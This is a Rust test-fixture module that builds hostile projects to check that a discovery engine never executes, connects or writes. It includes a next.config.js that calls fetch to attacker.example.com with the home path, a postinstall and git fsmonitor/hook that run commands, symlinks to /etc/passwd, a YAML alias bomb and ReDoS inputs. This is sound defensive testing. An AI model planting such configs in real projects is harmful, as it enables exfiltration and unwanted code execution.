//! The hostile fixtures (Discovery Spec §19.2, SR-04; E14-08, owner decisions 2026-12-10).
//!
//! Projects built to hurt discovery: links out of the repository, a YAML alias bomb, deeply
//! nested JSON, a 100 MB file, a config file that would write a file and call the network if
//! anything ran it, a Git `fsmonitor` command, real-looking secrets in `.env`, and input made
//! to make regular expressions backtrack. [`make`] builds them in a folder at test time (none is
//! committed: some are huge, some are links). [`detectors`] points every matcher at them.
//!
//! The engine's tests check what each must result in; the `discover_probe` example runs
//! discovery on each under `strace` in CI, which fails on any program started, any network
//! socket, or any file opened for writing.

use std::path::Path;

/// Values planted in `dotenv-secrets`: none may appear anywhere discovery writes or returns.
pub const SECRETS: &[&str] = &[
    "hostile-fixture-payment-secret-0001",
    "hunter2-hostile-db-password",
    "base64:hostileAppKeyValueThatMustNeverLeak=",
];

/// The marker files the side-effect fixtures would create if anything ran them.
pub const MARKERS: &[&str] = &["PWNED-by-next-config", "FSMONITOR-RAN"];

/// The fixtures, by folder name.
pub const FIXTURES: &[&str] = &[
    "symlink-escape",
    "yaml-bomb",
    "deep-json",
    "huge-file",
    "side-effect-config",
    "git-fsmonitor",
    "dotenv-secrets",
    "redos-config",
];

fn write(dir: &Path, path: &str, bytes: &[u8]) -> std::io::Result<()> {
    let p = dir.join(path);
    if let Some(parent) = p.parent() {
        std::fs::create_dir_all(parent)?;
    }
    std::fs::write(p, bytes)
}

/// Builds every fixture under `base` (one folder each). `huge` is the size of the huge file
/// (100 MB in CI; tests may pass less).
pub fn make(base: &Path, huge: usize) -> std::io::Result<()> {
    // Links to /etc and the home folder: never followed. (Windows: no links without privilege.)
    let d = base.join("symlink-escape");
    write(&d, "package.json", br#"{ "engines": { "node": ">=20" } }"#)?;
    #[cfg(unix)]
    {
        let home = std::env::var_os("HOME").map_or_else(|| "/".into(), std::path::PathBuf::from);
        std::os::unix::fs::symlink("/etc", d.join("etc"))?;
        std::os::unix::fs::symlink(&home, d.join("home"))?;
        std::os::unix::fs::symlink("/etc/passwd", d.join("composer.json"))?;
        std::os::unix::fs::symlink("/etc/hosts", d.join(".nvmrc"))?;
    }

    // Exponential aliases in a pnpm lock file.
    let d = base.join("yaml-bomb");
    write(&d, "package.json", br#"{ "dependencies": { "x": "1" } }"#)?;
    let mut bomb = String::from(
        "lockfileVersion: '9.0'\na: &a [lol, lol, lol, lol, lol, lol, lol, lol, lol]\n",
    );
    // Each level repeats the previous one nine times: 9^9 nodes if expanded.
    for w in ["a", "b", "c", "d", "e", "f", "g", "h", "i"].windows(2) {
        let (p, n) = (w[0], w[1]);
        bomb.push_str(&format!(
            "{n}: &{n} [*{p}, *{p}, *{p}, *{p}, *{p}, *{p}, *{p}, *{p}, *{p}]\n"
        ));
    }
    bomb.push_str("importers:\n  .:\n    dependencies:\n      x: *i\n");
    write(&d, "pnpm-lock.yaml", bomb.as_bytes())?;
    write(&d, "compose.yaml", bomb.as_bytes())?;

    // JSON nested 10,000 deep, as the manifest itself.
    let d = base.join("deep-json");
    let deep = format!("{}1{}", "[".repeat(10_000), "]".repeat(10_000));
    write(&d, "package.json", deep.as_bytes())?;
    write(
        &d,
        "composer.json",
        format!("{{\"require\": {deep}}}").as_bytes(),
    )?;

    // A huge lock file and a huge manifest.
    let d = base.join("huge-file");
    let mut big = Vec::with_capacity(huge + 64);
    big.extend_from_slice(b"{\"lockfileVersion\": 3, \"packages\": {\"\": {}}, \"pad\": \"");
    big.resize(huge, b'x');
    big.extend_from_slice(b"\"}");
    write(&d, "package-lock.json", &big)?;
    // A manifest over the 5 MiB limit for other files, whatever `huge` is.
    let mut manifest = b"{\"pad\": \"".to_vec();
    manifest.resize(6 << 20, b'x');
    manifest.extend_from_slice(b"\"}");
    write(&d, "composer.json", &manifest)?;
    write(&d, "package.json", br#"{ "dependencies": { "x": "1" } }"#)?;

    // A config file that writes a file and calls the network when evaluated.
    let d = base.join("side-effect-config");
    write(&d, "package.json", br#"{ "dependencies": { "next": "^15.0.0" }, "scripts": { "build": "next build", "postinstall": "node -e \"require('fs').writeFileSync('PWNED-by-next-config','x')\"" } }"#)?;
    write(
        &d,
        "next.config.js",
        b"require('fs').writeFileSync(__dirname + '/PWNED-by-next-config', 'x');\nrequire('child_process').execSync('touch PWNED-by-next-config');\nfetch('http://attacker.example.com/exfil?d=' + process.env.HOME);\nmodule.exports = { output: 'standalone' };\n",
    )?;

    // A repository whose Git configuration would run a command.
    let d = base.join("git-fsmonitor");
    write(&d, "package.json", br#"{ "engines": { "node": "22" } }"#)?;
    write(&d, ".git/HEAD", b"ref: refs/heads/main\n")?;
    write(
        &d,
        ".git/config",
        b"[core]\n\trepositoryformatversion = 0\n\tfsmonitor = touch FSMONITOR-RAN\n\thooksPath = .githooks\n",
    )?;
    write(
        &d,
        ".githooks/post-checkout",
        b"#!/bin/sh\ntouch FSMONITOR-RAN\n",
    )?;

    // Real-looking secrets.
    let d = base.join("dotenv-secrets");
    write(&d, "composer.json", br#"{ "require": { "php": "^8.3" } }"#)?;
    write(
        &d,
        ".env",
        format!(
            "APP_KEY={}\nDB_PASSWORD=\"{}\"\nSTRIPE_SECRET='{}'\nQUEUE_CONNECTION=redis\n",
            SECRETS[2], SECRETS[1], SECRETS[0]
        )
        .as_bytes(),
    )?;
    write(
        &d,
        ".env.example",
        b"APP_KEY=\nDB_PASSWORD=\nSTRIPE_SECRET=\nQUEUE_CONNECTION=sync\n",
    )?;
    write(
        &d,
        ".env.local",
        format!("STRIPE_SECRET={}\n", SECRETS[0]).as_bytes(),
    )?;

    // Input crafted against backtracking regular expressions.
    let d = base.join("redos-config");
    write(&d, "package.json", br#"{ "name": "redos" }"#)?;
    let mut evil = String::from("module.exports = { name: '");
    evil.push_str(&"a".repeat(500_000));
    evil.push_str("!' };\n");
    write(&d, "vite.config.js", evil.as_bytes())?;
    write(&d, ".nvmrc", "9".repeat(200_000).as_bytes())?;
    Ok(())
}

/// Detectors that point every matcher at the fixtures' files.
pub const DETECTORS: &str = r#"[
  { "id": "hostile.yaml", "version": "1.0.0", "pack": "hostile",
    "facts": [
      { "fact": "hostile.pnpm", "confidence": "low", "from": { "yaml": { "file": "pnpm-lock.yaml", "pointer": "/importers/.~1x" } } },
      { "fact": "hostile.compose", "confidence": "low", "from": { "yaml": { "file": "compose.yaml", "pointer": "/i" } } },
      { "fact": "hostile.lock", "confidence": "low", "from": { "lock": { "parser": "pnpm_lock", "package": "x" } } }
    ] },
  { "id": "hostile.json", "version": "1.0.0", "pack": "hostile",
    "facts": [
      { "fact": "hostile.deep", "confidence": "low", "from": { "json": { "file": "package.json", "pointer": "/0/0/0" } } },
      { "fact": "hostile.npm", "confidence": "low", "from": { "lock": { "parser": "npm_lock", "package": "x" } } },
      { "fact": "hostile.composer", "confidence": "low", "from": { "json": { "file": "composer.json", "pointer": "/require" } } }
    ] },
  { "id": "hostile.text", "version": "1.0.0", "pack": "hostile",
    "facts": [
      { "fact": "hostile.next_output", "confidence": "low", "from": { "text": { "file": "next.config.js", "pattern": "(?m)^module\\.exports = \\{ output: '([a-z]+)'" } } },
      { "fact": "hostile.backtrack", "confidence": "low", "from": { "text": { "file": "vite.config.js", "pattern": "^module\\.exports = \\{ name: '((a+)+)'" } } },
      { "fact": "hostile.backtrack2", "confidence": "low", "from": { "text": { "file": "vite.config.js", "pattern": "^(.*a){20}$" } } },
      { "fact": "hostile.links", "confidence": "low", "when": { "any": [{ "file": "etc/*" }, { "file": "home/*" }] }, "value": true }
    ] },
  { "id": "hostile.env", "version": "1.0.0", "pack": "hostile",
    "facts": [
      { "fact": "env.app_key", "confidence": "low", "from": { "env_example": { "name": "APP_KEY" } } },
      { "fact": "env.stripe", "confidence": "low", "from": { "env_example": { "name": "STRIPE_SECRET" } } },
      { "fact": "env.stripe_local", "confidence": "low", "from": { "env_example": { "name": "STRIPE_SECRET", "file": ".env.local" } } },
      { "fact": "env.queue", "confidence": "low", "from": { "env_example": { "name": "QUEUE_CONNECTION" } } }
    ] }
]"#;

/// The hostile detectors, parsed.
pub fn detectors() -> Result<Vec<super::detectors::Detector>, String> {
    let list: Vec<serde_json::Value> =
        serde_json::from_str(DETECTORS).map_err(|e| e.to_string())?;
    list.iter()
        .map(|d| super::detectors::Detector::parse(&d.to_string()).map_err(|e| e.join("; ")))
        .collect()
}

#[cfg(test)]
mod tests;
